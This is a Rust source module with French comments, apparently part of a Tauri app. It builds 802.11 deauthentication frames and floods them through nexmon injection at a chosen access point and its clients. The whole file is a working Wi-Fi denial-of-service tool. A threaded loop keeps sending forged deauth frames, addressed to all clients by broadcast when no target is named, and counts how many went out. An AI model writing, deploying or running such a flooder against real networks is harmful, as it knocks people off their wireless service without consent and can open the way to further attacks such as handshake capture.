//! Injection de trames de déauthentification 802.11 via nexmon (`nexutil -s408`).
//!
//! La primitive d'injection (radiotap minimal + wrapper `rec` + base64 + appel nexutil)
//! vit dans [`crate::inject`] — partagée avec les futures features natives d'injection.
//! Ce module ne construit que la trame de déauthentification visant un BSSID (et
//! éventuellement un client). Le moniteur doit être actif sur le canal de la cible
//! (assuré via [`crate::monitor`]).
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;

use tauri::{AppHandle, Emitter};

use crate::inject;

static RUNNING: Mutex<Option<Arc<AtomicBool>>> = Mutex::new(None);
static SENT: AtomicU64 = AtomicU64::new(0);

/// Trame 802.11 de déauthentification (mgmt, sous-type 12).
fn deauth_frame(da: [u8; 6], bssid: [u8; 6], reason: u16) -> Vec<u8> {
    let mut f = vec![0xC0, 0x00, 0x00, 0x00]; // FC (deauth) + duration
    f.extend_from_slice(&da); // Addr1 destination
    f.extend_from_slice(&bssid); // Addr2 source = AP
    f.extend_from_slice(&bssid); // Addr3 BSSID
    f.extend_from_slice(&[0x00, 0x00]); // seq ctrl
    f.extend_from_slice(&reason.to_le_bytes()); // reason code
    f
}

/// Démarre un flood de déauth vers `bssid` (et `client` si fourni, sinon broadcast) sur `channel`.
pub fn start(app: AppHandle, bssid: &str, client: Option<String>, channel: u32) -> Result<(), String> {
    {
        let guard = RUNNING.lock().map_err(|_| "verrou empoisonné")?;
        if guard.is_some() {
            return Err("une injection est déjà en cours".to_owned());
        }
    }
    let bssid_bytes = inject::parse_mac(bssid)?;
    let da = match client.as_deref().filter(|c| !c.is_empty()) {
        Some(c) => inject::parse_mac(c)?,
        None => [0xff; 6],
    };
    crate::monitor::on(channel)?;

    let frame = [inject::radiotap(0x02), deauth_frame(da, bssid_bytes, 7)].concat();

    let running = Arc::new(AtomicBool::new(true));
    SENT.store(0, Ordering::Relaxed);
    if let Ok(mut guard) = RUNNING.lock() {
        *guard = Some(running.clone());
    }
    thread::spawn(move || {
        while running.load(Ordering::Relaxed) {
            for _ in 0..8 {
                if !running.load(Ordering::Relaxed) {
                    break;
                }
                let _ = inject::send(&frame); // flood best-effort : échec par trame ignoré
                SENT.fetch_add(1, Ordering::Relaxed);
            }
            let _ = app.emit("nsdeck-deauth", serde_json::json!({ "sent": SENT.load(Ordering::Relaxed) }));
            thread::sleep(Duration::from_millis(80));
        }
    });
    Ok(())
}

pub fn stop() {
    if let Ok(mut guard) = RUNNING.lock() {
        if let Some(running) = guard.take() {
            running.store(false, Ordering::Relaxed);
        }
    }
}

pub fn active() -> bool {
    RUNNING.lock().map(|g| g.is_some()).unwrap_or(false)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn deauth_frame_layout() {
        let f = deauth_frame([0xff; 6], [1, 2, 3, 4, 5, 6], 7);
        assert_eq!(f.len(), 26);
        assert_eq!(&f[0..4], &[0xC0, 0x00, 0x00, 0x00]);
        assert_eq!(&f[4..10], &[0xff; 6]); // DA
        assert_eq!(&f[10..16], &[1, 2, 3, 4, 5, 6]); // SA = BSSID
        assert_eq!(&f[24..26], &[7, 0]); // reason LE
    }
}
